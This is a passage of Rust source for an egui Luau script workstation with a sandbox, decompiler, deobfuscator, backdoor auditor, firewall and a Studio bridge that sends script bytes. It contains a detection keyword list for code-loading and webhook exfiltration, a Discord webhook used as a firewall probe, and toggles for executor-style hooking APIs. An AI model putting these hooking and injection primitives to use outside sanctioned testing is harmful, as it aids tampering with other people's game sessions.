#![warn(clippy::pedantic)]

use std::{
    collections::{BTreeMap, VecDeque},
    f32::consts::TAU,
    fmt::Write as _,
    fs,
    path::{Path, PathBuf},
    sync::Arc,
    thread,
    time::{Duration, Instant},
};

use beryllium_plug::{CompactHeader, FrameCodecConfig, FrameMode, PlugConfig, PlugEvent};
use eframe::egui::{
    self, Align, Align2, Color32, CornerRadius, CursorIcon, FontFamily, FontId, Frame, LayerId,
    Layout, Margin, Order, Pos2, Rect, RichText, ScrollArea, Sense, Stroke, StrokeKind,
    TextBuffer, TextEdit, Vec2, ViewportCommand,
};
use flume::{Receiver, Sender};
use sha2::{Digest, Sha256};

use beryllium::{
    bridge_inspector::TrafficDirection,
    bridge_trust::{BinaryTrustReport, BridgeTrustTier, TrustPolicy},
    debugger::{DebuggerSnapshot, RemoteCallRecord},
    friction_gate::{DefaultFocusButton, FrictionStage},
    ghost_run::GhostDiff,
    ipc::{BridgeHub, PlugId},
};

use crate::{
    analyzer::{self, AnalysisReport, DiagnosticSeverity},
    compiler::{self, CompileArtifact, CompileOptions, TransportCodec},
    decompiler::{self, DecompileArtifact},
    deobfuscator::{self, AuditVerdict, DeobfuscationReport, RiskLevel},
    firewall::{CapabilityFirewall, FirewallDecision, FirewallSelfTestReport},
    highlighter::HighlightCache,
    kernel_sandbox::{KernelIsolationReport, KernelLayerStatus},
    sandbox::{LuauSandbox, SandboxExecResult, SuncReport},
    theme::{self, BerylliumTheme, VectorIcon},
};
const MAX_TERMINAL_LINES: usize = 1000;
const BOOT_DURATION_SECS: f32 = 3.0;
const INTRO_FADE_SECS: f32 = 0.28;
const EXIT_FADE_SECS: f32 = 0.22;
const TAB_TRANSITION_SECS: f32 = 0.20;
const AUTO_SAVE_DEBOUNCE_MS: u64 = 1500;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum NavTab {
    Home,
    Editor,
    Compiler,
    SuncSandbox,
    Auditor,
    BridgeInspector,
    KernelFirewall,
    Settings,
}

impl NavTab {
    const TOP_ICONS: [Self; 6] = [
        Self::Home,
        Self::Editor,
        Self::Compiler,
        Self::SuncSandbox,
        Self::Auditor,
        Self::Settings,
    ];

    const fn icon_and_label(self) -> (VectorIcon, &'static str, &'static str) {
        match self {
            Self::Home => (
                VectorIcon::Home,
                "Overview",
                "Workstation status & architecture summary",
            ),
            Self::Editor => (VectorIcon::Code, "Editor", "Luau script editor & terminal"),
            Self::Compiler => (
                VectorIcon::Cpu,
                "Compiler",
                "Decompiler, deobfuscator & bytecode",
            ),
            Self::SuncSandbox => (
                VectorIcon::Globe,
                "sUNC",
                "Isolated mlua sandbox & API compliance",
            ),
            Self::Auditor => (
                VectorIcon::Shield,
                "Analysis",
                "Dual-stage deobfuscator & backdoor audit",
            ),
            Self::BridgeInspector => (
                VectorIcon::Link,
                "Bridge",
                "Studio bridge & Tier 1-3 trust verifier",
            ),
            Self::KernelFirewall => (
                VectorIcon::Ban,
                "Firewall",
                "Kernel isolation & VFS capability jail",
            ),
            Self::Settings => (
                VectorIcon::Gear,
                "Options",
                "Appearance, transitions & UI debugger",
            ),
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum CompilerViewMode {
    Deobfuscated,
    BackdoorAudit,
    DecompiledLuau,
    BytecodeDisasm,
    MinifiedSource,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TerminalDockTab {
    Terminal,
    StaticAnalysis,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum AuditorViewMode {
    DeobfuscatedSource,
    BackdoorReport,
    UnpackedPayloads,
    StaticHeatmap,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TermKind {
    Success,
    Error,
    Warning,
    InfoPrint,
    Command,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum TermFilter {
    All,
    Success,
    Errors,
    Warnings,
    Info,
}

impl TermFilter {
    const fn next(self) -> Self {
        match self {
            Self::All => Self::Success,
            Self::Success => Self::Errors,
            Self::Errors => Self::Warnings,
            Self::Warnings => Self::Info,
            Self::Info => Self::All,
        }
    }

    const fn label(self) -> &'static str {
        match self {
            Self::All => "Filter: All",
            Self::Success => "Filter: OK",
            Self::Errors => "Filter: Errors",
            Self::Warnings => "Filter: Warnings",
            Self::Info => "Filter: Info",
        }
    }
}

struct TerminalLine {
    kind: TermKind,
    text: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum DataModelContext {
    OfflineSandbox,
    PlaytestClient,
    PlaytestServer,
    EditModeLocked,
}

impl DataModelContext {
    const fn label(self) -> &'static str {
        match self {
            Self::OfflineSandbox => "Offline Sandbox",
            Self::PlaytestClient => "Playtest Client",
            Self::PlaytestServer => "Playtest Server",
            Self::EditModeLocked => "Edit Mode (Locked)",
        }
    }
}

struct ScriptTab {
    title: String,
    source: String,
    highlighter: HighlightCache,
    dirty: bool,
}

impl ScriptTab {
    fn new(title: impl Into<String>, source: impl Into<String>) -> Self {
        Self {
            title: title.into(),
            source: source.into(),
            highlighter: HighlightCache::default(),
            dirty: false,
        }
    }
}

enum WorkerCmd {
    ExecuteSandbox(String),
    ExecuteSuncSample(String),
    RunSuncBenchmark,
    ResetSandbox,
    ProbeKernel,
    RunFirewallSelfTest,
    FlushVfsToJail(String),
    CheckOutboundUrl {
        url: String,
        method: String,
    },
    AnalyzeSource(String),
    Deobfuscate {
        origin_title: String,
        source: String,
        run_honeypot: bool,
        opts: CompileOptions,
    },
    CompileOnly {
        source: String,
        opts: CompileOptions,
    },
    CompileAndDecompile {
        source: String,
        opts: CompileOptions,
    },
    Minify {
        source: String,
        preserve_lines: bool,
    },
    Beautify(String),
}

enum WorkerEvent {
    SandboxDone(Result<SandboxExecResult, String>),
    SuncSampleDone(Result<SandboxExecResult, String>),
    SuncDone(Result<SuncReport, String>),
    SandboxReset(Result<KernelIsolationReport, String>),
    KernelProbed {
        report: KernelIsolationReport,
        verified: Result<(), String>,
    },
    FirewallSelfTest(FirewallSelfTestReport),
    VfsFlushed(Result<Vec<PathBuf>, String>),
    OutboundUrlChecked {
        url: String,
        result: Result<usize, String>,
    },
    Analyzed(AnalysisReport),
    Deobfuscated {
        origin_title: String,
        report: DeobfuscationReport,
        compile: Result<CompileArtifact, String>,
        decompile: Result<DecompileArtifact, String>,
    },
    Compiled(Result<CompileArtifact, String>),
    CompiledAndDecompiled {
        compile: Result<CompileArtifact, String>,
        decompile: Result<DecompileArtifact, String>,
    },
    Minified(Result<compiler::MinifyArtifact, String>),
    Beautified(String),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum BridgeSubTab {
    PlugsAndBytes,
    PacketInspector,
    BinaryTrust,
    ApiToggles,
    ManifestEditor,
}

#[derive(Debug, Clone)]
enum PendingFrictionAction {
    RunLuau(String),
    InspectBinaryCleared(PathBuf),
}
pub struct BerylliumApp {
    theme: BerylliumTheme,
    boot_started: Instant,
    boot_complete: bool,
    main_entered_at: Option<Instant>,
    exiting_started: Option<Instant>,
    tab_switched_at: Instant,
    active_nav: NavTab,
    compiler_view: CompilerViewMode,
    terminal_dock_tab: TerminalDockTab,
    auditor_view: AuditorViewMode,
    terminal_collapsed: bool,
    terminal_height: f32,
    sidebar_collapsed: bool,
    scripts_folder_open: bool,
    autoexec_folder_open: bool,
    explorer_search: String,
    workspace_files: Vec<String>,
    context: DataModelContext,
    tabs: Vec<ScriptTab>,
    active_script_tab: usize,
    renaming_tab: Option<usize>,
    rename_buf: String,
    cursor_line: usize,
    cursor_col: usize,
    terminal_logs: VecDeque<TerminalLine>,
    terminal_input: String,
    term_search: String,
    term_filter: TermFilter,
    term_block_info: bool,
    term_auto_scroll: bool,
    opt_level: u8,
    pre_minify: bool,
    codec: TransportCodec,
    auto_save: bool,
    last_edit_at: Option<Instant>,
    last_saved_status: String,
    self_hash_short: String,
    manifest_preview: String,

    // Bridge Hub, Tier 1-3 Trust & Two-Stage Friction Gate
    bridge_hub: Arc<BridgeHub>,
    bridge_subtab: BridgeSubTab,
    bridge_plugs: Vec<(PlugId, String)>,
    active_plug_id: Option<PlugId>,
    bridge_uri_input: String,
    bridge_frame_mode: FrameMode,
    bridge_lz4_enabled: bool,
    bridge_tx_channel: u16,
    bridge_tx_meta: u16,
    bridge_tx_payload: String,
    bridge_tx_hex_mode: bool,
    bridge_binary_path: String,
    bridge_last_binary_report: Option<Result<BinaryTrustReport, String>>,
    bridge_events: VecDeque<(Instant, PlugEvent)>,
    bridge_api_toggles: BTreeMap<&'static str, bool>,
    bridge_manifest_status: Option<(bool, String)>,
    friction_phrase_draft: String,
    friction_remember_session: bool,
    friction_last_ticket_id: Option<u64>,
    pending_friction_action: Option<(u64, PendingFrictionAction)>,

    // Worker pipeline & security state
    firewall: Arc<CapabilityFirewall>,
    cmd_tx: Sender<WorkerCmd>,
    evt_rx: Receiver<WorkerEvent>,
    worker_busy: bool,
    last_kernel: Option<KernelIsolationReport>,
    last_kernel_verified: Option<Result<(), String>>,
    last_fw_selftest: Option<FirewallSelfTestReport>,
    fw_allowlist_input: String,
    fw_url_probe_input: String,
    fw_url_probe_status: Option<(bool, String)>,
    last_compile: Option<CompileArtifact>,
    last_decompile: Option<DecompileArtifact>,
    last_deobf: Option<DeobfuscationReport>,
    deobf_honeypot: bool,
    deobf_highlighter: HighlightCache,
    sunc_sample_highlighter: HighlightCache,
    sunc_sample_logs: Vec<TerminalLine>,
    last_sunc: Option<SuncReport>,
    last_analysis: AnalysisReport,
    sunc_only_failures: bool,
    last_minified_preview: String,

    // Visual & UX Switches
    show_line_numbers: bool,
    show_minimap: bool,
    word_wrap: bool,
    parallax_enabled: bool,
    liquid_sheen: bool,
    debug_mode: bool,
    debug_hover_bounds: bool,
    glass_opacity_scale: f32,
    editor_font_size: f32,

    // Smooth parallax & frame telemetry
    parallax_current: Vec2,
    last_frame_instant: Instant,
    frame_ms_smoothed: f32,
}

impl BerylliumApp {
    #[must_use]
    pub fn new(cc: &eframe::CreationContext<'_>, self_hash_short: String) -> Self {
        theme::setup_clean_fonts(&cc.egui_ctx);
        let theme = BerylliumTheme::load_from_disk(Path::new("themes/fluent-obsidian.toml"));
        theme.apply_to_ctx(&cc.egui_ctx, 1.0);

        let manifest_preview = fs::read_to_string("bridges/bridge.manifest.toml")
            .unwrap_or_else(|_| "# bridges/bridge.manifest.toml not found".to_owned());

        let firewall = Arc::new(CapabilityFirewall::default());
        let fw_worker = Arc::clone(&firewall);
        let (cmd_tx, cmd_rx) = flume::unbounded::<WorkerCmd>();
        let (evt_tx, evt_rx) = flume::unbounded::<WorkerEvent>();
        let ctx_clone = cc.egui_ctx.clone();
        thread::Builder::new()
            .name("beryllium-runtime-worker".to_owned())
            .stack_size(4 * 1024 * 1024)
            .spawn(move || runtime_worker_loop(&cmd_rx, &evt_tx, &ctx_clone, fw_worker))
            .ok();

        let initial_analysis = analyzer::analyze_luau_source(HELLO_BERYLLIUM_SCRIPT);
        let _ = cmd_tx.send(WorkerCmd::ProbeKernel);
        let _ = cmd_tx.send(WorkerCmd::RunFirewallSelfTest);
        let _ = cmd_tx.send(WorkerCmd::RunSuncBenchmark);

        let mut logs = VecDeque::with_capacity(32);
        logs.push_back(TerminalLine {
            kind: TermKind::Command,
            text: "beryllium@workstation:~$ boot --target=luau --sandbox=mlua".to_owned(),
        });
        logs.push_back(TerminalLine {
            kind: TermKind::Success,
            text: "[OK] Compiler, CFG/SSA LBC v14 Decompiler, Kernel Probe & Capability Firewall ready"
                .to_owned(),
        });
        logs.push_back(TerminalLine {
            kind: TermKind::InfoPrint,
            text: "Auto-save enabled (1.5s idle). Double-click any tab to rename it.".to_owned(),
        });

        let ws_root = firewall.policy_snapshot().workspace_root;
        let workspace_files = scan_workspace_scripts(&ws_root);

        let bridge_hub = Arc::new(BridgeHub::new(TrustPolicy::default()));
        let mut bridge_api_toggles = BTreeMap::new();
        for api_name in [
            "hookmetamethod",
            "hookfunction",
            "getgc",
            "decompile",
            "firesignal",
            "Drawing",
            "crypt",
            "lz4",
            "getgenv",
            "request",
        ] {
            bridge_api_toggles.insert(api_name, true);
        }

        Self {
            theme,
            boot_started: Instant::now(),
            boot_complete: false,
            main_entered_at: None,
            exiting_started: None,
            tab_switched_at: Instant::now(),
            active_nav: NavTab::Editor,
            compiler_view: CompilerViewMode::Deobfuscated,
            terminal_dock_tab: TerminalDockTab::Terminal,
            auditor_view: AuditorViewMode::DeobfuscatedSource,
            terminal_collapsed: false,
            terminal_height: 215.0,
            sidebar_collapsed: false,
            scripts_folder_open: true,
            autoexec_folder_open: false,
            explorer_search: String::new(),
            workspace_files,
            context: DataModelContext::OfflineSandbox,
            tabs: vec![ScriptTab::new("Untitled 1", HELLO_BERYLLIUM_SCRIPT)],
            active_script_tab: 0,
            renaming_tab: None,
            rename_buf: String::new(),
            cursor_line: 1,
            cursor_col: 1,
            terminal_logs: logs,
            terminal_input: String::new(),
            term_search: String::new(),
            term_filter: TermFilter::All,
            term_block_info: false,
            term_auto_scroll: true,
            opt_level: 1,
            pre_minify: true,
            codec: TransportCodec::Auto,
            auto_save: true,
            last_edit_at: None,
            last_saved_status: "Saved".to_owned(),
            self_hash_short,
            manifest_preview,
            firewall,
            cmd_tx,
            evt_rx,
            worker_busy: true,
            last_kernel: None,
            last_kernel_verified: None,
            last_fw_selftest: None,
            fw_allowlist_input: String::new(),
            fw_url_probe_input: "https://discord.com/api/webhooks/1/test".to_owned(),
            fw_url_probe_status: None,
            last_compile: None,
            last_decompile: None,
            last_deobf: None,
            deobf_honeypot: true,
            deobf_highlighter: HighlightCache::default(),
            sunc_sample_highlighter: HighlightCache::default(),
            sunc_sample_logs: Vec::new(),
            last_sunc: None,
            last_analysis: initial_analysis,
            sunc_only_failures: false,
            last_minified_preview: String::new(),
            show_line_numbers: true,
            show_minimap: true,
            word_wrap: false,
            parallax_enabled: true,
            liquid_sheen: true,
            debug_mode: false,
            debug_hover_bounds: false,
            glass_opacity_scale: 1.0,
            editor_font_size: 13.5,
            parallax_current: Vec2::ZERO,
            last_frame_instant: Instant::now(),
            frame_ms_smoothed: 16.6,
            bridge_hub,
            bridge_subtab: BridgeSubTab::PlugsAndBytes,
            bridge_plugs: Vec::new(),
            active_plug_id: None,
            bridge_uri_input: "pipe://beryllium_studio".to_owned(),
            bridge_frame_mode: FrameMode::CompactHeader,
            bridge_lz4_enabled: true,
            bridge_tx_channel: 1,
            bridge_tx_meta: 0,
            bridge_tx_payload: "42 45 01 00".to_owned(),
            bridge_tx_hex_mode: true,
            bridge_binary_path: "bridges/studio-bridge.dll".to_owned(),
            bridge_last_binary_report: None,
            bridge_events: VecDeque::with_capacity(128),
            bridge_api_toggles,
            bridge_manifest_status: None,
            friction_phrase_draft: String::new(),
            friction_remember_session: false,
            friction_last_ticket_id: None,
            pending_friction_action: None,
        }
    }

    fn current_compile_options(&self) -> CompileOptions {
        CompileOptions {
            opt_level: self.opt_level,
            debug_level: 2,
            type_info_level: 1,
            pre_minify: self.pre_minify,
            validate_ast: true,
            codec: self.codec,
        }
    }

    fn active_title(&self) -> String {
        self.tabs
            .get(self.active_script_tab)
            .map_or_else(|| "Untitled 1".to_owned(), |t| t.title.clone())
    }

    fn active_source(&self) -> String {
        self.tabs
            .get(self.active_script_tab)
            .map_or_else(String::new, |t| t.source.clone())
    }

    fn push_term(&mut self, kind: TermKind, line: impl Into<String>) {
        if self.terminal_logs.len() >= MAX_TERMINAL_LINES {
            self.terminal_logs.pop_front();
        }
        self.terminal_logs.push_back(TerminalLine {
            kind,
            text: line.into(),
        });
    }

    fn upsert_cloned_deobfuscated_tab(&mut self, origin_title: &str, clean_code: String) {
        let clone_name = if origin_title.ends_with(" deobfuscated") {
            origin_title.to_owned()
        } else {
            format!("{origin_title} deobfuscated")
        };

        if let Some(existing_idx) = self.tabs.iter().position(|t| t.title == clone_name) {
            if let Some(tab) = self.tabs.get_mut(existing_idx) {
                tab.source = clean_code;
                tab.dirty = true;
            }
            self.active_script_tab = existing_idx;
        } else {
            let mut new_tab = ScriptTab::new(clone_name, clean_code);
            new_tab.dirty = true;
            self.tabs.push(new_tab);
            self.active_script_tab = self.tabs.len() - 1;
        }
        self.last_edit_at = Some(Instant::now());
        let _ = self
            .cmd_tx
            .send(WorkerCmd::AnalyzeSource(self.active_source()));
    }

    #[allow(clippy::too_many_lines)]
    fn drain_worker_events(&mut self) {
        while let Ok(evt) = self.evt_rx.try_recv() {
            match evt {
                WorkerEvent::Analyzed(report) => {
                    self.last_analysis = report;
                }
                WorkerEvent::SandboxDone(Ok(res)) => {
                    self.worker_busy = false;
                    if res.logs.is_empty() {
                        self.push_term(
                            TermKind::Success,
                            format!(
                                "[OK] Executed cleanly in {} ms (no output).",
                                res.elapsed_ms
                            ),
                        );
                    } else {
                        for line in res.logs {
                            if line.starts_with("[WARN]") {
                                self.push_term(TermKind::Warning, line);
                            } else if line.starts_with("[ERR]") {
                                self.push_term(TermKind::Error, line);
                            } else {
                                self.push_term(TermKind::InfoPrint, line);
                            }
                        }
                        self.push_term(
                            TermKind::Success,
                            format!("[OK] Executed in {} ms.", res.elapsed_ms),
                        );
                    }
                }
                WorkerEvent::SandboxDone(Err(err)) => {
                    self.worker_busy = false;
                    self.push_term(TermKind::Error, format!("[ERR] Sandbox: {err}"));
                }
                WorkerEvent::SuncSampleDone(Ok(res)) => {
                    self.worker_busy = false;
                    self.sunc_sample_logs.clear();
                    for line in res.logs {
                        let kind = if line.starts_with("[WARN]") {
                            TermKind::Warning
                        } else if line.starts_with("[ERR]") {
                            TermKind::Error
                        } else {
                            TermKind::InfoPrint
                        };
                        self.sunc_sample_logs
                            .push(TerminalLine { kind, text: line });
                    }
                    self.sunc_sample_logs.push(TerminalLine {
                        kind: TermKind::Success,
                        text: format!(
                            "[OK] Sample ran inside sUNC sandbox in {} ms.",
                            res.elapsed_ms
                        ),
                    });
                }
                WorkerEvent::SuncSampleDone(Err(err)) => {
                    self.worker_busy = false;
                    self.sunc_sample_logs.clear();
                    self.sunc_sample_logs.push(TerminalLine {
                        kind: TermKind::Error,
                        text: format!("[ERR] {err}"),
                    });
                }
                WorkerEvent::SuncDone(Ok(report)) => {
                    self.worker_busy = false;
                    let kind = if report.passed == report.total {
                        TermKind::Success
                    } else {
                        TermKind::Warning
                    };
                    self.push_term(
                        kind,
                        format!(
                            "[sUNC] {}/{} ({:.1}%) passed in {} ms",
                            report.passed, report.total, report.score_pct, report.elapsed_ms
                        ),
                    );
                    self.last_sunc = Some(report);
                }
                WorkerEvent::SuncDone(Err(err)) => {
                    self.worker_busy = false;
                    self.push_term(TermKind::Error, format!("[ERR] sUNC failed: {err}"));
                }
                WorkerEvent::SandboxReset(Ok(k_report)) => {
                    self.worker_busy = false;
                    self.last_kernel = Some(k_report);
                    self.push_term(
                        TermKind::Success,
                        "[OK] Sandbox VM, VirtualFS & Kernel Probe reset.",
                    );
                }
                WorkerEvent::SandboxReset(Err(err)) => {
                    self.worker_busy = false;
                    self.push_term(TermKind::Error, format!("[ERR] VM reset failed: {err}"));
                }
                WorkerEvent::KernelProbed { report, verified } => {
                    self.worker_busy = false;
                    let kind = if verified.is_ok() {
                        TermKind::Success
                    } else {
                        TermKind::Warning
                    };
                    self.push_term(
                        kind,
                        format!(
                            "[KERNEL] {} ({} us) | capable={}",
                            report.platform,
                            report.probe_micros,
                            report.is_fully_capable()
                        ),
                    );
                    self.last_kernel = Some(report);
                    self.last_kernel_verified = Some(verified);
                }
                WorkerEvent::FirewallSelfTest(rep) => {
                    self.worker_busy = false;
                    let kind = if rep.passed == rep.total {
                        TermKind::Success
                    } else {
                        TermKind::Error
                    };
                    self.push_term(
                        kind,
                        format!(
                            "[FIREWALL] Self-Test {}/{} vectors blocked.",
                            rep.passed, rep.total
                        ),
                    );
                    self.last_fw_selftest = Some(rep);
                }
                WorkerEvent::VfsFlushed(Ok(paths)) => {
                    self.worker_busy = false;
                    self.push_term(
                        TermKind::Success,
                        format!(
                            "[VFS] Flushed {} jailed file(s) safely to disk.",
                            paths.len()
                        ),
                    );
                }
                WorkerEvent::VfsFlushed(Err(err)) => {
                    self.worker_busy = false;
                    self.push_term(TermKind::Error, format!("[ERR] VFS flush: {err}"));
                }
                WorkerEvent::OutboundUrlChecked { url, result } => {
                    self.worker_busy = false;
                    match result {
                        Ok(addr_count) => {
                            let msg =
                                format!("ALLOWED ({addr_count} validated endpoint IP(s)): {url}");
                            self.fw_url_probe_status = Some((true, msg.clone()));
                            self.push_term(TermKind::Success, format!("[HTTP] {msg}"));
                        }
                        Err(err) => {
                            let msg = format!("BLOCKED: {err}");
                            self.fw_url_probe_status = Some((false, msg.clone()));
                            self.push_term(TermKind::Warning, format!("[HTTP] {msg}"));
                        }
                    }
                }
                WorkerEvent::Deobfuscated {
                    origin_title,
                    report,
                    compile,
                    decompile,
                } => {
                    self.worker_busy = false;
                    let kind = match report.verdict {
                        AuditVerdict::Clean => TermKind::Success,
                        AuditVerdict::Suspicious => TermKind::Warning,
                        AuditVerdict::HighRiskBackdoor => TermKind::Error,
                    };
                    self.push_term(
                        kind,
                        format!(
                            "[DEOBF] {} (Risk {}/100) | {} passes · {} escapes · {} folds · {} state-machines · {} renamed ({} ms)",
                            report.verdict.label(),
                            report.risk_score,
                            report.stats.passes,
                            report.stats.escapes_decoded,
                            report.stats.constants_folded,
                            report.stats.states_unflattened,
                            report.stats.vars_renamed,
                            report.stats.elapsed_ms
                        ),
                    );

                    if let Ok(c) = compile {
                        self.last_compile = Some(c);
                    }
                    if let Ok(d) = decompile {
                        self.last_decompile = Some(d);
                    }

                    let clean_code = report.clean_source.clone();
                    self.last_deobf = Some(report);
                    self.upsert_cloned_deobfuscated_tab(&origin_title, clean_code);
                    self.compiler_view = CompilerViewMode::Deobfuscated;
                    self.switch_nav(NavTab::Compiler);
                }
                WorkerEvent::Compiled(Ok(art)) => {
                    self.worker_busy = false;
                    self.push_term(
                        TermKind::Success,
                        format!(
                            "[OK] Compiled LBC v{} in {} us | {} {} B -> {} B ({:.1}%) | IPC {} B",
                            art.bytecode_version,
                            art.compile_micros,
                            art.payload.codec.tag(),
                            art.payload.raw_len,
                            art.payload.bytes.len(),
                            art.payload.ratio_pct(),
                            art.ipc_packet_bytes
                        ),
                    );
                    self.last_compile = Some(art);
                }
                WorkerEvent::Compiled(Err(err)) => {
                    self.worker_busy = false;
                    self.push_term(TermKind::Error, format!("[ERR] Compile failed: {err}"));
                }
                WorkerEvent::CompiledAndDecompiled { compile, decompile } => {
                    self.worker_busy = false;
                    match compile {
                        Ok(art) => {
                            self.push_term(
                                TermKind::Success,
                                format!(
                                    "[OK] Compiled LBC v{} in {} us ({} B -> {} B {}, {:.1}%)",
                                    art.bytecode_version,
                                    art.compile_micros,
                                    art.payload.raw_len,
                                    art.payload.bytes.len(),
                                    art.payload.codec.tag(),
                                    art.payload.ratio_pct(),
                                ),
                            );
                            self.last_compile = Some(art);
                        }
                        Err(err) => {
                            self.push_term(TermKind::Error, format!("[ERR] Compile failed: {err}"));
                            self.last_compile = None;
                        }
                    }
                    match decompile {
                        Ok(dec) => {
                            self.push_term(
                                TermKind::Success,
                                format!(
                                    "[OK] Decompiled {} protos / {} insns in {} us",
                                    dec.proto_count, dec.instruction_count, dec.elapsed_micros,
                                ),
                            );
                            self.last_decompile = Some(dec);
                        }
                        Err(err) => {
                            self.push_term(
                                TermKind::Error,
                                format!("[ERR] Decompile failed: {err}"),
                            );
                            self.last_decompile = None;
                        }
                    }
                }
                WorkerEvent::Minified(Ok(min)) => {
                    self.worker_busy = false;
                    let saved = min.original_bytes.saturating_sub(min.minified_bytes);
                    self.push_term(
                        TermKind::Success,
                        format!(
                            "[OK] Minified in {} us: {} B -> {} B (saved {} B, {} comments, {} consts, {} dead branches)",
                            min.elapsed_micros,
                            min.original_bytes,
                            min.minified_bytes,
                            saved,
                            min.comments_stripped,
                            min.folded_constants,
                            min.dead_branches_stripped
                        ),
                    );
                    self.last_minified_preview = min.code;
                }
                WorkerEvent::Minified(Err(err)) => {
                    self.worker_busy = false;
                    self.push_term(TermKind::Error, format!("[ERR] Minify failed: {err}"));
                }
                WorkerEvent::Beautified(pretty) => {
                    self.worker_busy = false;
                    if let Some(tab) = self.tabs.get_mut(self.active_script_tab) {
                        tab.source = pretty;
                        tab.dirty = true;
                        self.last_edit_at = Some(Instant::now());
                        let title = tab.title.clone();
                        self.push_term(TermKind::Success, format!("[OK] Formatted '{title}'."));
                    }
                    let _ = self
                        .cmd_tx
                        .send(WorkerCmd::AnalyzeSource(self.active_source()));
                }
            }
        }
    }

    fn collect_luau_friction_findings(&self, source: &str) -> Vec<String> {
        let mut findings = Vec::new();
        if self.context == DataModelContext::EditModeLocked {
            findings.push(
                "Target DataModel is Edit Mode (Locked) — mutations can affect .rbxl project state."
                    .to_owned(),
            );
        }
        if let Some(deobf) = &self.last_deobf
            && matches!(
                deobf.verdict,
                AuditVerdict::Suspicious | AuditVerdict::HighRiskBackdoor
            )
        {
            findings.push(format!(
                "Backdoor Auditor verdict: {} (Risk {}/100)",
                deobf.verdict.label(),
                deobf.risk_score
            ));
        }

        for diag in &self.last_analysis.diagnostics {
            let rule_lower = diag.rule.to_ascii_lowercase();
            let msg_lower = diag.message.to_ascii_lowercase();
            let is_risk = matches!(diag.severity, DiagnosticSeverity::Error)
                || rule_lower.contains("security")
                || rule_lower.contains("obfusc")
                || rule_lower.contains("backdoor")
                || msg_lower.contains("loadstring")
                || msg_lower.contains("getfenv")
                || msg_lower.contains("httpservice")
                || msg_lower.contains("webhook")
                || msg_lower.contains("require(");
            if is_risk {
                findings.push(format!(
                    "[{}] L{} {}: {}",
                    diag.severity.tag(),
                    diag.line,
                    diag.rule,
                    diag.message
                ));
            }
        }

        if findings.is_empty()
            && (source.contains("loadstring(") || source.contains("getfenv("))
        {
            findings.push("Dynamic code-loading primitive detected (loadstring/getfenv).".to_owned());
        }
        findings
    }

    fn dispatch_sandbox_exec(&mut self, source: String) {
        if self.worker_busy {
            return;
        }
        self.terminal_collapsed = false;
        self.terminal_dock_tab = TerminalDockTab::Terminal;
        self.worker_busy = true;
        let _ = self.cmd_tx.send(WorkerCmd::ExecuteSandbox(source));
    }

    fn dispatch_exec(&mut self, source: String) {
        if self.context == DataModelContext::OfflineSandbox {
            self.dispatch_sandbox_exec(source);
            return;
        }

        let Some(plug_id) = self.active_plug_id else {
            self.push_term(
                TermKind::Warning,
                format!(
                    "[STUDIO] Context is '{}' but no Plug is open. Opening Bridge tab — click 'Open Plug' (e.g. http://127.0.0.1:7780).",
                    self.context.label()
                ),
            );
            self.switch_nav(NavTab::BridgeInspector);
            return;
        };

        let target_meta: u16 = match self.context {
            DataModelContext::OfflineSandbox => 0,
            DataModelContext::PlaytestClient => 1,
            DataModelContext::PlaytestServer => 2,
            DataModelContext::EditModeLocked => 3,
        };

        let header = CompactHeader {
            channel: 1, // BE_CH_EXECUTE
            meta: target_meta,
            ..CompactHeader::default()
        };

        match self.bridge_hub.send_bytes_ex(plug_id, header, source.as_bytes()) {
            Ok(()) => {
                self.terminal_collapsed = false;
                self.terminal_dock_tab = TerminalDockTab::Terminal;
                self.push_term(
                    TermKind::Success,
                    format!(
                        "[STUDIO] Sent {} byte(s) to {} via Plug #{} (ch=1, meta={target_meta}).",
                        source.len(),
                        self.context.label(),
                        plug_id.0
                    ),
                );
            }
            Err(err) => {
                self.push_term(
                    TermKind::Error,
                    format!("[STUDIO] Failed sending to Plug #{}: {err}", plug_id.0),
                );
            }
        }
    }

    fn trigger_execute(&mut self) {
        if self.worker_busy && self.context == DataModelContext::OfflineSandbox {
            return;
        }
        let source = self.active_source();
        let findings = self.collect_luau_friction_findings(&source);
        if !findings.is_empty() {
            let (ticket_id, permit_opt) = self.bridge_hub.trust().request_luau_clearance(
                &self.active_title(),
                source.as_bytes(),
                findings,
            );
            if let Some(permit) = permit_opt {
                debug_assert!(permit.kernel_sandbox_enforced() && permit.blocklist_enforced());
                self.dispatch_exec(source);
            } else {
                self.pending_friction_action =
                    Some((ticket_id, PendingFrictionAction::RunLuau(source)));
                self.push_term(
                    TermKind::Warning,
                    format!(
                        "[GATE] Execution paused for Two-Stage Friction Gate clearance (ticket #{ticket_id})."
                    ),
                );
            }
            return;
        }
        self.dispatch_exec(source);
    }

    fn poll_bridge_hub(&mut self, ctx: &egui::Context) {
        for ev in self.bridge_hub.poll_events() {
            match &ev {
                PlugEvent::Listening { endpoint } => {
                    self.push_term(TermKind::InfoPrint, format!("[PLUG] Listening on {endpoint}"));
                }
                PlugEvent::Connected { peer } => {
                    self.push_term(TermKind::Success, format!("[PLUG] Connected: {peer}"));
                }
                PlugEvent::Disconnected { peer, reason } => {
                    let msg = reason.as_deref().unwrap_or("clean close");
                    self.push_term(
                        TermKind::Warning,
                        format!("[PLUG] Disconnected {peer} ({msg})"),
                    );
                }
                PlugEvent::Rejected { peer, reason } => {
                    self.push_term(TermKind::Error, format!("[PLUG] Rejected {peer}: {reason}"));
                }
                PlugEvent::FrameDropped { direction, reason } => {
                    self.push_term(
                        TermKind::Warning,
                        format!("[PLUG] Dropped {direction} frame: {reason}"),
                    );
                }
                PlugEvent::IoError { detail } => {
                    self.push_term(TermKind::Error, format!("[PLUG] I/O error: {detail}"));
                }
            }
            if self.bridge_events.len() >= 200 {
                self.bridge_events.pop_front();
            }
            self.bridge_events.push_back((Instant::now(), ev));
        }

        let plug_ids: Vec<PlugId> = self.bridge_plugs.iter().map(|(id, _)| *id).collect();
        for id in plug_ids {
            for frame in self.bridge_hub.drain_frames(id, 32) {
                let bytes = frame.as_bytes();
                match frame.header.channel {
                    0 => {
                        // BE_CH_CONTROL
                        if bytes.first() == Some(&1) {
